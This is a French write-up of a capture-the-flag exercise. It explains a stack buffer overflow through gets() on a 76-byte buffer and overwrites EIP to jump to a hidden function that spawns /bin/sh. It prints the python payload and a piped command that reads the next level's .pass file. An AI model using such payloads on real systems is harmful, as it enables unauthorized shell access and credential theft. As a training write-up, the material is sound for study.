Exercice level1 - Explication de la résolution

1. Analyse initiale :
	- Décompilation du binaire avec Ghidra pour comprendre le fonctionnement du programme.
	- La fonction main est très simple :

```c
void main(void)
{
  char local_50 [76];
  gets(local_50);
  return;
}
```

2. Vulnérabilité :
	- La fonction `gets` ne vérifie pas la taille de l'entrée utilisateur.
	- Le buffer `local_50` fait 76 octets. Si on saisit plus de 76 caractères, on écrase la mémoire adjacente, notamment l'adresse de retour (EIP).

3. Exploitation :
	- Avec gdb et pattern/wiremask, on trouve l'offset exact pour écraser EIP. J'utilise le pattern_create.rb pour générer un chaine
  - Lance le programme avec gdb-peda pour avoir les informations sur EIP quand le programme crash. Je run le programme et je colles la chaine de caractère. La valeur d'EIP est récupérer puis passer a pattern_offset.rb. L'offset nécéssaire est donc de 76 caractères.

4. Recherche d'une fonction intéressante :
	- En analysant le binaire, on trouve une fonction `run()` qui affiche un message puis lance un shell :

```c
void run(void)
{
  fwrite("Good... Wait what?\n",1,0x13,stdout);
  system("/bin/sh");
  return;
}
```

	- On récupère l'adresse de cette fonction pour l'injecter dans EIP. Ici 0x08048444 quand on prend l'adresse de la première ligne quand on fait ```disas run``` dans gdb.
	- Commande pour écraser EIP avec l'adresse de run :
	  ```bash
	  python -c 'print "A" * 76 + "\x44\x84\x04\x08"'
	  ```

5. Exécution de la commande souhaitée :
	- Le shell lancé par `run()` se ferme à la fin du programme. Pour exécuter une commande, on la passe juste après l'exploit :
	  ```bash
	  (python -c 'print "A" * 76 + "\x44\x84\x04\x08"'; echo cat /home/user/level2/.pass) | ./level1
	  ```

6. Validation :
	- On récupère ainsi le mot de passe du niveau suivant.

Résumé :
Le programme est vulnérable à un buffer overflow via `gets`. On exploite cette faille pour rediriger l'exécution vers une fonction cachée qui donne un shell, puis on exécute la commande pour obtenir le mot de passe du niveau suivant.
